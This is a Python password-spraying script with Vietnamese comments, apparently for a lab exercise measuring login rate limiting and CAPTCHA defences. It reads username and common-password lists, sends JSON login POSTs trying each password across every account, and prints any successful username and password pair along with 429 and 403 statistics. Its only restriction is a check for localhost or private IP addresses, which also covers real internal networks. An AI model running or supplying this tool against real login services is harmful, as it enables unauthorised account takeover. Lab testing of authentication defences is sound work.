#!/usr/bin/env python3
"""Password spraying giới hạn trong môi trường lab nội bộ."""
import argparse
import sys
import ipaddress
import json
import socket
import time
import urllib.error
import urllib.request
from pathlib import Path
from urllib.parse import urlparse


def validate_lab_url(url):
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError("URL không hợp lệ.")
    if parsed.hostname.lower() == "localhost":
        return
    try:
        ips = {ipaddress.ip_address(x[4][0]) for x in
               socket.getaddrinfo(parsed.hostname, parsed.port or (443 if parsed.scheme == "https" else 80))}
    except socket.gaierror as exc:
        raise ValueError(str(exc)) from exc
    if not ips or not all(x.is_private or x.is_loopback for x in ips):
        raise ValueError("Chỉ được chạy trên localhost/IP private của lab.")


def read_list(filename):
    values = [x.strip() for x in Path(filename).read_text(encoding="utf-8").splitlines()
              if x.strip() and not x.lstrip().startswith("#")]
    if not values:
        raise ValueError(f"File rỗng: {filename}")
    return values


def attempt(url, user, password, timeout):
    data = json.dumps({"username": user, "password": password}).encode()
    req = urllib.request.Request(url, data=data,
        headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as res:
            return res.status, res.headers.get("Retry-After")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers.get("Retry-After")
    except (urllib.error.URLError, TimeoutError):
        return 0, None


def main():
    # Cửa sổ dòng lệnh Windows mặc định không in được tiếng Việt khi chuyển hướng đầu ra
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8")
    ap = argparse.ArgumentParser(description="Thử một số mật khẩu trên nhiều tài khoản trong lab.")
    ap.add_argument("--url", required=True)
    ap.add_argument("--users", required=True, help="File mỗi dòng một username")
    ap.add_argument("--passwords", required=True, help="File mỗi dòng một mật khẩu phổ biến")
    ap.add_argument("--timeout", type=float, default=5)
    args = ap.parse_args()
    try:
        validate_lab_url(args.url)
        users, passwords = read_list(args.users), read_list(args.passwords)
    except (ValueError, OSError) as exc:
        ap.error(str(exc))

    total, blocked, started_blocking = 0, 0, None
    start = time.perf_counter()
    stop = False
    # Password spraying: một mật khẩu lần lượt trên tất cả tài khoản trước khi đổi mật khẩu.
    for password in passwords:
        for user in users:
            status, retry = attempt(args.url, user, password, args.timeout)
            total += 1
            if status == 429:
                blocked += 1
                if started_blocking is None:
                    started_blocking = total
                    print(f"Bắt đầu bị HTTP 429 tại request #{total} (Retry-After={retry or 'N/A'}).")
                stop = True
                break
            if status == 200:
                print(f"[THÀNH CÔNG] username={user}, password={password}")
            # 403: bản secure yêu cầu CAPTCHA sau vài lần thử. Script không giải
            # CAPTCHA nên coi 403 là một lần thử bị chặn bình thường, không phải lỗi.
            elif status not in (401, 403):
                print(f"[!] Request #{total}: HTTP {status}")
                if status == 0:
                    stop = True
                    break
        if stop:
            break

    print("\n===== KẾT QUẢ SPRAY =====")
    print(f"Tổng request: {total}")
    print(f"Số lần 429: {blocked}")
    print(f"Request đầu tiên bị chặn: {started_blocking or 'Chưa bị chặn'}")
    print(f"Thời gian: {time.perf_counter() - start:.3f} giây")


if __name__ == "__main__":
    main()
